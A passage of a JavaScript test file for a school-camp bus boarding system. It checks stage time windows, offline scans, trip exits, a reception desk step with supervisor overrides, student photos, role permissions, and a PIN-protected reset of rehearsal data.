 post({action:'receptionUndo',token:post({action:'login',username:'rcs',password:'rcs-12345'}).token,studentId:'7002'});
 const l2=post({action:'leaderSummary',token:T});assert(l2.direct===0&&l2.boarded===ls.boarded-1,'undo: back to 0 direct');}
// ---- the window closes: refused; a short grace for scans made offline; the phone's own time is used if believable
win('S1',-HR,-20*60e3);
r=post({action:'scan',token:t1,studentId:'7002',op:'board',clientId:'s2'});assert(!r.success&&r.code==='NO_STAGE','window ended 20 min ago: refused');
win('S1',-HR,-5*60e3);
r=post({action:'scan',token:t1,studentId:'7007',op:'board',clientId:'s3'});assert(r.success&&/بعد انتهاء نافذة/.test(book.Scans.rows[book.Scans.rows.length-1][7]),'window ended 5 min ago: inside the 15-minute grace, accepted and marked late');
win('S1',-2*HR,-40*60e3);
r=post({action:'scan',token:t2,studentId:'7008',op:'board',clientTime:Date.now()-50*60e3,clientId:'s4'});assert(r.success&&!/بعد انتهاء/.test(book.Scans.rows[book.Scans.rows.length-1][7]),'offline scan MADE inside the window (phone time) is accepted although it arrives after the grace');
r=post({action:'scan',token:t1,studentId:'7002',op:'board',clientTime:Date.now()-10*HR,clientId:'s5'});assert(!r.success&&r.code==='NO_STAGE','a phone time older than 6 hours is not believed');
r=post({action:'scan',token:t1,studentId:'7002',op:'board',clientTime:Date.now()+HR,clientId:'s5b'});assert(!r.success&&r.code==='NO_STAGE','a phone time in the future is not believed');
win('S1',-12*HR,-11*HR);
// ---- S3 open: trip out — trip students only, on ANY trip bus; the bus he really took is recorded
win('S3',-HR,HR);
r=post({action:'roster',token:t2});assert(r.stage.id==='S3'&&r.stage.dir==='out'&&r.mine.total===2,'trip stage: every trip student counts for every trip bus');
r=post({action:'scan',token:t2,studentId:'7003',op:'board'});assert(!r.success&&r.code==='NOT_IN_STAGE'&&/خروج الرحلة/.test(r.error),'not registered for the trip: refused');
r=post({action:'scan',token:t2,studentId:'7001',op:'board',clientId:'s6'});assert(r.success&&r.student.state==='on_trip','bus-1 student leaves on bus 2: recorded (any trip bus)');
{const row=book.Scans.rows[book.Scans.rows.length-1];assert(row[2]==='exit'&&row[3]==='2','... written as EXIT on the bus he really took');}
assert(st('7001')==='on_trip','roster shows him ON TRIP');
r=post({action:'busState',token:t1});assert(!r.missing.some(x=>x.id==='7001'),'a student on the trip is not "missing"');
r=post({action:'scan',token:t1,studentId:'7001',op:'undo'});assert(!r.success&&r.code==='NOT_LAST','his own bus supervisor cannot undo a trip exit someone else recorded');
r=post({action:'scan',token:t2,studentId:'7001',op:'undo'});assert(r.success&&r.student.state==='boarded','the recorder undoes it: back IN the camp');
r=post({action:'scan',token:t2,studentId:'7001',op:'board',clientId:'s7'});assert(r.success&&r.student.state==='on_trip','... and records it again');
r=post({action:'scan',token:t1,studentId:'7002',op:'board',clientId:'s8'});assert(r.success&&r.student.state==='on_trip'&&r.warn==='NO_ARRIVAL','a trip student who never arrived is recorded going out, flagged');
r=post({action:'scan',token:t1,studentId:'7002',op:'undo'});assert(r.success,'... undone');
win('S3',-3*HR,-2*HR);
// ---- S4 (4-6 departure) and S5 (trip return) are open AT THE SAME TIME: each student is matched to his own stage
win('S4',-HR,HR);win('S5',-HR,HR);
r=post({action:'scan',token:t1,studentId:'7004',op:'board',clientId:'s9'});assert(r.success&&r.stage.id==='S4'&&r.student.state==='departed','overlap: a grade-5 student goes to the 4-6 departure');
r=post({action:'scan',token:t1,studentId:'7004',op:'undo'});assert(r.success&&r.student.state==='none','... undone');
r=post({action:'scan',token:t1,studentId:'7001',op:'board',clientId:'s10'});assert(r.success&&r.stage.id==='S5'&&r.student.state==='boarded','overlap: the trip student goes to the trip RETURN: back IN the camp');
r=post({action:'scan',token:t2,studentId:'7003',op:'board',clientId:'s11'});assert(!r.success&&r.code==='DUPLICATE'||!r.success&&r.code==='NOT_IN_STAGE','overlap: grade 11 (not trip, already in) gets no stage');
r=post({action:'scan',token:t1,studentId:'7002',op:'board',clientId:'s12'});assert(r.success&&r.stage.id==='S5'&&r.student.state==='boarded','trip student (never scanned out here) returns');
// 7002's trip EXIT was scanned offline during S3's window and reaches us only now, after his return
r=post({action:'scan',token:t2,studentId:'7002',op:'board',clientTime:Date.now()-150*60e3,clientId:'s13'});assert(r.success&&r.stage.id==='S3','the late trip exit is accepted: it was made inside S3 (phone time)');
assert(st('7002')==='boarded','ORDER BY STAGE: the late exit does NOT put him back on the trip');
r=post({action:'scan',token:t1,studentId:'7001',op:'board',clientId:'s14'});assert(!r.success&&r.code==='DUPLICATE','return twice = duplicate');
win('S4',-9*HR,-8*HR);win('S5',-6*HR,-5*HR);
// ---- S6 open: departure 7-11 (everybody, trip students included)
win('S6',-HR,HR);
r=post({action:'scan',token:t1,studentId:'7004',op:'board'});assert(!r.success&&r.code==='NOT_IN_STAGE','grade 5 is not in the 7-11 departure');
r=post({action:'scan',token:t2,studentId:'7001',op:'board'});assert(!r.success&&r.code==='OTHER_BUS','departure: own bus again (not a trip stage)');
r=post({action:'scan',token:t1,studentId:'7001',op:'board',clientId:'s15'});assert(r.success&&r.student.state==='departed'&&!r.warn,'trip student leaves with everyone: DEPARTED');
r=post({action:'scan',token:t1,studentId:'7001',op:'board',clientId:'s16'});assert(!r.success&&r.code==='DUPLICATE','departure twice = duplicate');
r=post({action:'scan',token:t1,studentId:'7009',op:'board',clientId:'s17'});assert(r.success&&r.warn==='NO_ARRIVAL'&&r.student.state==='departed','leaving without an arrival record: recorded, flagged for the secretariat');
r=post({action:'scan',token:t1,studentId:'7009',op:'undo'});assert(r.success&&r.student.state==='none','undo of a departure: back to before');
r=post({action:'busState',token:t1});assert(!r.missing.some(x=>x.id==='7001'),'a departed student is not "missing"');
r=post({action:'scan',token:t2,studentId:'7003',op:'withdraw'});assert(!r.success&&r.code==='FORBIDDEN','a bus supervisor cannot mark a student as left with permission');
r=post({action:'scan',token:T,studentId:'7003',op:'withdraw'});assert(r.success,'withdraw needs the custody permission (admin has it)');r=post({action:'scan',token:t2,studentId:'7003',op:'board'});assert(!r.success&&r.code==='WITHDRAWN','withdrawn: refused in a stage');
r=post({action:'stages',token:T});const s6=r.stages.find(x=>x.id==='S6'),s3=r.stages.find(x=>x.id==='S3');
assert(s6.status==='live'&&s6.done===1&&s6.perBus.length===2&&s3.status==='done'&&s3.done===2,'board: S6 live (progress per bus); S3 done with both trip exits counted (one arrived late)');
// ---- the sheet check
win('S6',-30*HR,-29*HR);
r=post({action:'checkStudentSheet',token:T});assert(r.report.ok&&r.report.notes.some(n=>/الرحلة الخارجية: 2/.test(n)),'sheet check: windows fine, no overlap between stages that share students, trip students counted');
book.Bus.rows.push(['تمهيدي','ط7010','1','7010','أزرق','99990110','']);r=post({action:'checkStudentSheet',token:T});assert(!r.report.ok&&r.report.problems.some(p=>/صفّهم غير مفهوم/.test(p)),'sheet check: a grade the stages cannot read is a problem');
r=post({action:'checkStudentSheet',token:T});assert(r.report.problems.some(p=>/«ط7010» رقم 7010 في السطر \d+ \(الصف المكتوب: تمهيدي\)/.test(p)),'sheet check: the student with an unreadable class is named, with his number and sheet row');
assert(run('stageIncludes_')({grades:[7,8,9,10,11]},{cls:'تمهيدي',trip:false})===true&&run('stageIncludes_')({grades:[7,8,9,10,11]},{cls:'',trip:false})===true,'a student whose class cannot be read is accepted in a grade stage (not turned away at the bus)');
assert(run('stageIncludes_')({grades:[7,8,9,10,11]},{cls:'5',trip:false})===false&&run('stageIncludes_')({grades:[4,5,6]},{cls:'5',trip:false})===true,'a readable class still decides (5 is not in 7-11, is in 4-6)');
assert(run('stageIncludes_')({grades:[7,8],tripOnly:true},{cls:'',trip:false})===false,'the trip-only rule still applies to him');
book.Bus.rows.push(['5','علي محمد أحمد الاختبار','1','7031','أخضر','99990131','']);book.Bus.rows.push(['5','محمد علي أحمد الاختبار','2','7032','أحمر','99990132','']);for(const k of Object.keys(cache))delete cache[k];
r=post({action:'checkStudentSheet',token:T});assert(r.report.notes.some(n=>/أسماء متشابهة/.test(n)&&/7031/.test(n)&&/7032/.test(n)&&/باص 1/.test(n)&&/باص 2/.test(n))&&!r.report.problems.some(p=>/أسماء/.test(p)),'sheet check: similar names are a NOTE with both numbers and buses, not a failure');
book.Bus.rows.pop();for(const k of ['students_v2'])delete cache[k];
srow('S2')[scol('Date')]='garbage';delete cache.stages_v2;r=post({action:'checkStudentSheet',token:T});assert(!r.report.ok&&r.report.problems.some(p=>/بلا تاريخ أو وقت صحيح/.test(p)&&/وصول 4-6/.test(p)),'sheet check: a stage whose Date / From / To cannot be read is a problem');
srow('S2')[scol('Date')]='2027-01-01';win('S1',-HR,HR);win('S6',-HR,HR);r=post({action:'checkStudentSheet',token:T});assert(!r.report.ok&&r.report.problems.some(p=>/تتداخل/.test(p)&&/وصول 7-11/.test(p)&&/مغادرة 7-11/.test(p)),'sheet check: two open windows that accept the same students are reported (ambiguous)');
// ---- back to no stages: the old behaviour returns
delete book.Stages;run('Object.keys(SHEET_MEMO_).forEach(function(k){delete SHEET_MEMO_[k];})');for(const k of Object.keys(cache))delete cache[k];
r=post({action:'scan',token:t1,studentId:'7004',op:'board',clientId:'s18'});assert(r.success&&r.student.state==='boarded'&&!r.stage,'no Stages tab: scanning works as before');
}

// ==== Reception before the bus (the first supervisor) + temporary exit from the bus ====
{
run('SETUP_createStages')();run('Object.keys(SHEET_MEMO_).forEach(function(k){delete SHEET_MEMO_[k];})');for(const k of Object.keys(cache))delete cache[k];
const SH2=book.Stages.rows[0],srow2=id=>book.Stages.rows.find(x=>x[0]===id),c2=n=>SH2.indexOf(n);
const HR2=3600e3,mus2=ms=>new Date(ms+4*HR2).toISOString();
function win2(id,a,b){const t=Date.now(),s0=mus2(t+a),e0=mus2(t+b),r=srow2(id);r[c2('Date')]=s0.slice(0,10);r[c2('From')]=s0.slice(11,16);r[c2('To')]=e0.slice(11,16);delete cache.stages_v2;}
['S1','S2','S3','S4','S5','S6'].forEach(i=>win2(i,-30*HR2,-29*HR2));win2('S1',-HR2,HR2);
book.Bus.rows.push(['7','ط7101','1','7101','أزرق','99990201',''],['8','ط7102','1','7102','أزرق','99990202',''],['9','ط7103','2','7103','أحمر','99990203',''],['9','ط7104','2','7104','أحمر','99990204',''],['10','ط7105','1','7105','أخضر','99990205','']);
for(const k of Object.keys(cache))delete cache[k];
const nScans=()=>book.Scans.rows.length;
let r=post({action:'scan',token:t1,studentId:'7101',op:'board',clientId:'rc-c0'});assert(r.success&&r.student.state==='boarded','no reception supervisor yet: the bus door works exactly as before');
r=post({action:'scan',token:t1,studentId:'7101',op:'undo'});assert(r.success,'(undo)');
r=post({action:'roster',token:t1});assert(r.counterOn===false,'roster says the reception step is not in use yet');
r=post({action:'createUser',token:T,username:'desk1',password:'d1-12345',fullName:'مشرف استلام 1',role:'supervisor',assignedBus:'1',permissions:['counter'],committees:[]});assert(r.success,'a reception supervisor (permission «counter», desk of bus 1) is created from the app');
const td=post({action:'login',username:'desk1',password:'d1-12345'}).token;
let n0=nScans();r=post({action:'scan',token:t1,studentId:'7102',op:'board',clientId:'rc-c1'});assert(!r.success&&r.code==='NO_COUNTER'&&/الاستلام/.test(r.error)&&nScans()===n0,'now the bus door refuses a student who did not pass reception (nothing written)');
// ---- Security V-02: a bus supervisor cannot skip the reception step by sending method «guardian» (or any unknown method)
{ const nA=book.AuditLog.rows.length; let n1=nScans();
  let v=post({action:'scan',token:t1,studentId:'7102',op:'board',method:'guardian',clientId:'v02-g1'});
  assert(!v.success&&v.code==='BAD_METHOD'&&nScans()===n1,'V-02: method «guardian» on a bus scan is refused and nothing is recorded');
  assert(book.AuditLog.rows.slice(nA).some(x=>x[2]==='SCAN_METHOD_REFUSED'&&x[1]==='sup1'&&/method=guardian/.test(x[4])),'V-02: the refused attempt is in the audit log (who, which student, which method)');
  v=post({action:'scan',token:t1,studentId:'7102',op:'board',method:'GUARDIAN ',clientId:'v02-g2'});assert(!v.success&&v.code==='BAD_METHOD','V-02: case / spacing tricks are refused too');
  v=post({action:'scan',token:t1,studentId:'7102',op:'board',method:'counter',clientId:'v02-g3'});assert(!v.success&&v.code==='BAD_METHOD'&&nScans()===n1,'V-02: any method outside qr / num / name / face is refused');
  for(const m of ['qr','num','name','face']){v=post({action:'scan',token:t1,studentId:'7102',op:'board',method:m,clientId:'v02-'+m});assert(!v.success&&v.code==='NO_COUNTER'&&nScans()===n1,'V-02: a normal «'+m+'» scan still meets the reception check (no reception yet -> refused, nothing written)');}
  assert(!book.Scans.rows.some(x=>x[1]==='7102'&&x[5]==='guardian'),'V-02: no guardian row was ever written for this student by a bus scan');
}
r=post({action:'roster',token:td});assert(r.success&&r.counterOn===true&&r.bus==='1'&&r.students.find(x=>x.id==='7102').counter===null,'the reception supervisor gets the list of his desk (bus 1), nobody received yet');
r=post({action:'scan',token:td,studentId:'7102',op:'board'});assert(!r.success,'the reception supervisor cannot record a boarding');
r=post({action:'counter',token:t1,studentId:'7102',op:'arrive',phone:'yes',passport:true});assert(!r.success,'a bus supervisor cannot record the reception step');
r=post({action:'counter',token:td,studentId:'7102',op:'arrive',phone:'yes'});assert(!r.success&&r.code==='BAD_REQUEST'&&/جواز/.test(r.error),'the passport must be confirmed');
r=post({action:'counter',token:td,studentId:'7102',op:'arrive',phone:'yes',passport:true,clientId:'rc-k1'});assert(r.success&&r.counter.phone===true&&/^\d\d:\d\d$/.test(r.counter.at)&&r.bus==='1','reception: arrived, phone received, passport handed');
r=post({action:'counter',token:td,studentId:'7102',op:'arrive',phone:'yes',passport:true,clientId:'rc-k1'});assert(r.success&&r.repeated,'the same request sent twice is applied once');
r=post({action:'counter',token:td,studentId:'7102',op:'arrive',phone:'no',passport:true});assert(!r.success&&r.code==='DUPLICATE'&&r.counter.phone===true,'reception twice is refused, and says what was recorded');
r=post({action:'counter',token:td,studentId:'7103',op:'arrive',phone:'no',passport:true});assert(r.success&&r.counter.phone===false&&r.bus==='2','any student may come to any desk (bus 2 at desk 1): «no phone» kept');
r=post({action:'lookup',token:td,q:'7103'});assert(r.success&&r.results[0].counter&&r.results[0].counter.phone===false,'search shows the reception record too');
const before=post({action:'roster',token:t1}).boarded;
r=post({action:'roster',token:t1});assert(r.students.find(x=>x.id==='7102').counter.phone===true,'the bus supervisor sees: arrived, phone received');
r=post({action:'scan',token:t1,studentId:'7102',op:'board',clientId:'rc-c2'});assert(r.success&&r.student.state==='boarded','after reception, one scan boards him (no extra button)');
r=post({action:'roster',token:t1});assert(r.boarded===before+1,'reception records never change the boarded count; only the boarding does');
// override at the bus door
n0=nScans();r=post({action:'scan',token:t2,studentId:'7104',op:'board',override:true,overrideReason:'أُبلغ القائد'});assert(!r.success&&r.code==='NO_COUNTER'&&nScans()===n0,'without the «override» permission the reason is not enough');
post({action:'updateUserAccess',token:T,targetUsername:'sup2',permissions:['checkin','override'],committees:[]});
const t2b=post({action:'login',username:'sup2',password:'p2-12345'}).token;
r=post({action:'scan',token:t2b,studentId:'7104',op:'board'});assert(!r.success&&r.code==='NO_COUNTER','holding «override» is not automatic: he must choose to override');
r=post({action:'scan',token:t2b,studentId:'7104',op:'board',override:true,overrideReason:'  '});assert(!r.success&&r.code==='NO_COUNTER','an override needs a reason');
r=post({action:'scan',token:t2b,studentId:'7104',op:'board',override:true,overrideReason:'أُبلغ القائد',clientId:'rc-c3'});assert(r.success&&r.student.state==='boarded','override with a reason: boarded');
{const H=book.Scans.rows[0],last=book.Scans.rows[book.Scans.rows.length-1];assert(String(last[H.indexOf('Notes')]).includes('تجاوز الاستلام: أُبلغ القائد'),'the override and its reason are written with the record');}
// temporary exit
r=post({action:'tempExit',token:t1,studentId:'7101',op:'out'});assert(!r.success&&r.code==='NOT_BOARDED','temporary exit only for a student on the bus');
r=post({action:'tempExit',token:t1,studentId:'7104',op:'out'});assert(!r.success&&r.code==='OTHER_BUS','temporary exit only for his own bus');
r=post({action:'tempExit',token:t1,studentId:'7102',op:'out',clientId:'rc-o1'});assert(r.success&&/^\d\d:\d\d$/.test(r.out),'temporary exit recorded with the time');
r=post({action:'roster',token:t1});{const x=r.students.find(y=>y.id==='7102');assert(x.state==='boarded'&&/^\d\d:\d\d$/.test(x.out)&&r.boarded===before+1,'he stays counted on the bus, marked out since HH:MM');}
r=post({action:'busStatus',token:t1,status:'departed'});assert(!r.success&&r.code==='STUDENT_OUT'&&/ط7102/.test(r.error),'«the bus is leaving» is refused while he is out (names him)');
r=post({action:'leaderSummary',token:T});{const b1=r.perBus.find(p=>p.bus==='1');assert(b1.out===1&&b1.counter>=1&&r.alerts.some(a=>a.type==='temp_out'&&a.bus==='1'&&a.count===1),'the leader sees: bus 1, one student out for a moment');}
r=post({action:'tempExit',token:t1,studentId:'7102',op:'back',clientId:'rc-o2'});assert(r.success&&r.out==='','return recorded');
r=post({action:'roster',token:t1});assert(r.students.find(x=>x.id==='7102').out==='','back on the bus');
r=post({action:'tempExit',token:t1,studentId:'7105',op:'back'});assert(r.success&&r.already,'a return without an exit changes nothing');
// leaving with someone out: only «override» with a reason
post({action:'tempExit',token:t2b,studentId:'7104',op:'out'});
r=post({action:'busStatus',token:t2b,status:'departed'});assert(!r.success&&r.code==='STUDENT_OUT','bus 2: refused while 7104 is out');
r=post({action:'busStatus',token:t2b,status:'departed',override:true,overrideReason:'سيلحق بباص آخر'});assert(r.success,'override with a reason lets the bus go, and it is audited');
r=post({action:'busStatus',token:t1,status:'departed'});assert(r.success,'bus 1 (nobody out) leaves normally');
// undo of a reception
r=post({action:'counter',token:td,studentId:'7102',op:'undo'});assert(!r.success&&r.code==='ALREADY_BOARDED','a reception cannot be undone once the student is on the bus');
r=post({action:'counter',token:td,studentId:'7103',op:'undo'});assert(r.success&&r.counter===null,'his own reception, within two minutes: undone');
r=post({action:'counter',token:td,studentId:'7103',op:'undo'});assert(!r.success&&r.code==='NOTHING_TO_UNDO','nothing left to undo');
// trips and departures do not need the reception step
win2('S1',-30*HR2,-29*HR2);win2('S6',-HR2,HR2);
r=post({action:'scan',token:t1,studentId:'7105',op:'board',clientId:'rc-c9'});assert(r.success&&r.student.state==='departed','a departure stage does not ask for the reception step');
// switching the reception supervisor off brings back the old behaviour
win2('S6',-30*HR2,-29*HR2);win2('S1',-HR2,HR2);
r=post({action:'setUserActive',token:T,targetUsername:'desk1',active:false});assert(r.success,'the reception account is switched off from the app');
r=post({action:'scan',token:t1,studentId:'7101',op:'board',clientId:'rc-c10'});assert(r.success,'no active reception supervisor: the bus door no longer asks for it');
}
// ==== The bus of a supervisor must be a bus of the student sheet ====
{
let r=post({action:'busOptions',token:T});assert(r.success&&r.loaded===true&&r.buses.some(b=>b.bus==='1'&&b.total>0),'bus options: the buses of the student sheet with their student counts');
r=post({action:'busOptions',token:t1});assert(!r.success,'only users managers see the bus options');
r=post({action:'createUser',token:T,username:'bz1',password:'bz-12345',fullName:'ب',role:'supervisor',permissions:['checkin'],assignedBus:'باص 33',committees:[]});assert(!r.success&&/33/.test(r.error)&&/غير موجود/.test(r.error),'«باص 33»: not in the sheet, refused with the buses that exist');
r=post({action:'createUser',token:T,username:'bz2',password:'bz-12345',fullName:'ب',role:'supervisor',permissions:['checkin'],assignedBus:'باص ٢',committees:[]});assert(r.success&&book.Users.rows.find(x=>x.includes('bz2')).includes('2'),'«باص ٢» (word + Arabic digit) is cleaned to the plain number 2');
r=post({action:'updateUserAccess',token:T,targetUsername:'bz2',permissions:['checkin'],committees:[],assignedBus:'77'});assert(!r.success&&/غير موجود/.test(r.error),'editing a user to a bus that does not exist is refused');
r=post({action:'updateUserAccess',token:T,targetUsername:'bz2',permissions:['checkin'],committees:[],assignedBus:''});assert(r.success,'a user may have no bus (empty)');
}
// ==== The reception supervisor sees every student; a bus that is not in the sheet is said so ====
{
post({action:'createUser',token:T,username:'desk9',password:'d9-12345',fullName:'استلام 9',role:'supervisor',permissions:['counter'],committees:[]});
const td9=post({action:'login',username:'desk9',password:'d9-12345'}).token;
let r=post({action:'roster',token:td9,mode:'counter'});assert(r.success&&r.desk===true&&r.students.length===run('readStudents_()').students.length&&r.buses.length>=2&&r.students.every(x=>!('phone' in x)&&!('contact' in x)),'reception without any bus: the list of EVERY student, the buses to filter by, no phones');
r=post({action:'counter',token:td9,studentId:'7001',op:'arrive',phone:'yes',passport:true});assert(r.success,'he may receive a student of any bus');
r=post({action:'roster',token:td9,mode:'counter'});{const a=r.students.find(x=>x.id==='7001');assert(a.counter&&a.counter.ts>0,'every received student carries the time (to list the newest first)');}
r=post({action:'roster',token:td9});assert(!r.success||r.desk!==true,'without mode=counter the normal bus roster rules apply');
r=post({action:'roster',token:t1,mode:'counter'});assert(!r.desk,'a bus supervisor cannot ask for the reception list');
post({action:'createUser',token:T,username:'gone1',password:'g1-12345',fullName:'ب',role:'supervisor',permissions:['checkin'],committees:[]});
const sh=book.Users.rows[0].indexOf('AssignedBus'),ur=book.Users.rows.find(x=>x[0]==='gone1');ur[sh]='33';for(const k of Object.keys(cache))delete cache[k];
const tg=post({action:'login',username:'gone1',password:'g1-12345'}).token;
r=post({action:'roster',token:tg});assert(r.success&&r.busMissing===true&&r.bus==='33'&&r.students.length===0,'a bus that is not in the student sheet: told so (not a silent empty list)');
}
// ==== Photos taken at the reception point: shown to the bus supervisor (no face recognition) ====
{
for(const k of Object.keys(cache))delete cache[k];
const IMG='data:image/jpeg;base64,'+'A'.repeat(8000);
post({action:'createUser',token:T,username:'deskp',password:'dp-12345',fullName:'استلام صور',role:'supervisor',permissions:['counter'],committees:[]});
const tdp=post({action:'login',username:'deskp',password:'dp-12345'}).token;
const bus1=run('readStudents_()').students.find(x=>x.bus==='1'),bus2=run('readStudents_()').students.find(x=>x.bus==='2');
let r=post({action:'photoSave',token:t1,studentId:bus1.id,image:IMG});assert(!r.success,'a bus supervisor cannot save photos (reception only)');
r=post({action:'photoSave',token:tdp,studentId:bus1.id,image:'data:image/png;base64,AAAA'});assert(!r.success&&r.code==='BAD_IMAGE','only a small JPEG is accepted');
r=post({action:'photoSave',token:tdp,studentId:bus1.id,image:'data:image/jpeg;base64,'+'A'.repeat(50000)});assert(!r.success&&r.code==='BAD_IMAGE','a photo that is too big is refused');
r=post({action:'photoSave',token:tdp,studentId:bus1.id,image:IMG});assert(r.success&&book.Photos&&book.Photos.rows.length===2,'reception saves the photo (one row in the Photos tab)');
r=post({action:'photoSave',token:tdp,studentId:bus1.id,image:IMG.replace('AAAA','BBBB')});assert(r.success&&book.Photos.rows.length===2,'a new photo of the same student replaces the old one');
r=post({action:'photoSave',token:tdp,studentId:bus2.id,image:IMG});assert(r.success,'a student of another bus (any desk)');
r=post({action:'roster',token:t1});assert(r.students.find(x=>x.id===bus1.id).hasPhoto===true&&r.photoEpoch!==undefined,'the bus roster says who has a photo');
r=post({action:'photoGet',token:t1,ids:[bus1.id,bus2.id]});assert(r.success&&/BBBB/.test(r.photos[bus1.id])&&!!r.photos[bus2.id],'the bus supervisor may get any student photo (a student at the wrong bus is recognised)');
r=post({action:'photoGet',token:t1,list:true});assert(r.success&&r.others.some(x=>x.id===bus2.id&&x.at>0&&x.bus===bus2.bus)&&!r.others.some(x=>x.id===bus1.id)&&!/image|phone/i.test(JSON.stringify(r.others)),'the list of photographed students of the other buses: no photos, no phones');
assert(!post({action:'photoGet',list:true}).success,'the list needs a sign-in');
assert(!post({action:'pkLogin',clientDataJSON:'x'}).success&&book.AuditLog.rows.some(x=>x[2]==='PASSKEY_REFUSED'),'a refused face sign-in leaves its reason in the audit log');
r=post({action:'photoGet',token:tdp,ids:[bus1.id,bus2.id]});assert(r.success&&r.photos[bus1.id]&&r.photos[bus2.id],'reception may see any photo');
r=post({action:'roster',token:tdp,mode:'counter'});assert(r.students.filter(x=>x.hasPhoto).length===2,'the reception list marks who has a photo');
r=post({action:'photosDeleteAll',token:t1});assert(!r.success,'only users managers may delete all photos');
const e0=post({action:'roster',token:t1}).photoEpoch;
r=post({action:'photosDeleteAll',token:T});assert(r.success&&r.deleted===2,'«delete all photos»: 2 deleted');
assert(!book.Photos.rows.slice(1).some(x=>String(x[3]||'').length>0),'no image is left in the sheet');
r=post({action:'roster',token:t1});assert(r.photoEpoch!==e0&&!r.students.some(x=>x.hasPhoto),'the epoch changed (phones drop their copies) and nobody has a photo');
r=post({action:'photoGet',token:t1,ids:[bus1.id]});assert(r.success&&!r.photos[bus1.id],'nothing to fetch after the deletion');
}

// ---- reset after the rehearsals (admin only): archive copy, records cleared, setup kept, everyone signed out, old offline records refused
{
for(const k of Object.keys(cache))delete cache[k];
let tA=post({action:'login',username:'Admin',password:'pw-12345'}).token, ts1=post({action:'login',username:'sup1',password:'p1-12345'}).token;
post({action:'createUser',token:tA,username:'mgr1',password:'m1-12345',fullName:'مدير مستخدمين',role:'secretariat',permissions:['manage'],committees:[]});
const tm=post({action:'login',username:'mgr1',password:'m1-12345'}).token;
const IMG2='data:image/jpeg;base64,'+'B'.repeat(6000), deskT=post({action:'login',username:'deskp',password:'dp-12345'}).token;
const sb=run('readStudents_()').students.find(x=>x.bus==='1');
post({action:'photoSave',token:deskT,studentId:sb.id,image:IMG2});
const before=Date.now()-1000;
post({action:'createCase',token:ts1,type:'other',text:'بلاغ بروفة',clientId:'rs-case1'});
const usersBefore=book.Users.rows.length, studentsBefore=book.Bus.rows.length, auditBefore=book.AuditLog.rows.length;
assert(book.Scans.rows.length>1&&book.Photos.rows.length>1,'there is rehearsal data to clear');
let r=post({action:'resetPreview',token:tm});assert(!r.success,'only the admin role may reset (a users manager may not)');
r=post({action:'resetPreview',token:ts1});assert(!r.success,'a supervisor may not reset');
r=post({action:'resetPreview',token:tA});assert(r.success&&r.tabs.find(x=>x.tab==='Scans').rows>0&&r.hasPin===false,'preview lists what will be cleared, with counts');
assert(r.hasPin===false,'preview says no PIN is set yet');
r=post({action:'resetEventData',token:tA,pin:'123456'});assert(!r.success&&r.code==='NO_PIN'&&book.Scans.rows.length>1,'no PIN set yet: the reset is refused');
r=post({action:'setResetPin',token:tm,newPin:'482915'});assert(!r.success,'a users manager cannot set the reset PIN (admin only)');
r=post({action:'setResetPin',token:tA,newPin:'12ab'});assert(!r.success&&r.code==='BAD_FORMAT','PIN must be 6-12 digits');
r=post({action:'setResetPin',token:tA,newPin:'482915'});assert(r.success,'the admin sets the PIN');
assert(!JSON.stringify(book.Settings.rows).includes('482915'),'the PIN itself is never stored (only a salted hash)');
r=post({action:'resetPreview',token:tA});assert(r.hasPin===true&&!('pin' in r),'preview says a PIN exists and never returns it');
r=post({action:'setResetPin',token:tA,newPin:'777777',oldPin:'000000'});assert(!r.success&&r.code==='BAD_PIN','changing the PIN needs the old one');
r=post({action:'resetEventData',token:tA,pin:'111111'});assert(!r.success&&r.code==='BAD_PIN'&&book.Scans.rows.length>1,'wrong PIN: nothing cleared');
r=post({action:'resetEventData',token:tA});assert(!r.success&&r.code==='BAD_PIN','no PIN sent: refused');
for(let i=0;i<3;i++)post({action:'resetEventData',token:tA,pin:'222222'});
r=post({action:'resetEventData',token:tA,pin:'482915'});assert(!r.success&&r.code==='PIN_LOCKED','5 wrong tries lock the reset, even for the right PIN');
assert(book.AuditLog.rows.some(x=>x[2]==='RESET_REFUSED'),'refusals are in the audit log');
delete cache['rpin_fail'];
if(!book.ExtraStudents)book.ExtraStudents={rows:[['Id','Name','Class','Team','Bus','Shirt','Note','AddedAt','AddedBy','Active','ClientId']]};
{const h=book.ExtraStudents.rows[0],row=h.map(()=>'');row[h.indexOf('Id')]='7777';row[h.indexOf('Name')]='طالب تجربة';row[h.indexOf('Active')]=true;book.ExtraStudents.rows.push(row);}
copyFail=true;r=post({action:'resetEventData',token:tA,pin:'482915'});copyFail=false;
assert(!r.success&&r.code==='BACKUP_FAILED'&&book.Scans.rows.length>1&&book.Photos.rows.length>1,'no archive copy -> nothing cleared');
const scansN=book.Scans.rows.length-1;
r=post({action:'resetEventData',token:tA,pin:'482915'});
assert(r.success&&r.counts.Scans===scansN&&r.signedOut===usersBefore-1&&/أرشيف/.test(r.archive),'reset done: counts, archive name, everyone signed out');
const cp=COPIES[COPIES.length-1];
assert(cp&&cp.book.Scans.rows.length-1===scansN,'the archive copy holds the rehearsal records');
assert(!cp.book.Photos.rows.slice(1).some(x=>String(x[3]||'').length>0),'the archive copy keeps NO photos');
for(const t of ['Scans','Photos','Cases','BusLive','Rounds'])if(book[t])assert(book[t].rows.length===1&&book[t].rows[0].length>1,t+' cleared, header kept');
assert(book.Users.rows.length===usersBefore&&book.Bus.rows.length===studentsBefore,'users and students kept');
assert(book.AuditLog.rows.length>auditBefore&&book.AuditLog.rows.some(x=>x[2]==='RESET_EVENT_DATA'),'the audit log is kept and records the reset');
r=post({action:'roster',token:ts1});assert(!r.success&&r.code==='REVOKED','old sessions are signed out');
tA=post({action:'login',username:'Admin',password:'pw-12345'}).token; ts1=post({action:'login',username:'sup1',password:'p1-12345'}).token;
r=post({action:'roster',token:ts1});assert(r.success&&r.students.every(x=>x.state!=='boarded'&&!x.counter&&!x.hasPhoto),'after the reset every student is «not arrived», no photo');
r=post({action:'scan',token:ts1,studentId:sb.id,op:'board',method:'qr',clientId:'rs-old',clientTime:before});
assert(!r.success&&r.code==='BEFORE_RESET'&&book.Scans.rows.length===1,'a record made on a phone before the reset is refused');
const deskT2=post({action:'login',username:'deskp',password:'dp-12345'}).token;
r=post({action:'counter',token:deskT2,op:'arrive',studentId:sb.id,phone:'yes',passport:true,clientId:'rs-c',clientTime:Date.now()});assert(r.success,'reception works again after the reset');
r=post({action:'scan',token:ts1,studentId:sb.id,op:'board',method:'qr',clientId:'rs-new',clientTime:Date.now()});
assert(r.success&&book.Scans.rows.length===3,'a new boarding after the reset works');
assert(book.ExtraStudents.rows.slice(1).every(x=>x.every(c=>c===''||c==null)),'students added by hand in the rehearsal are cleared too');
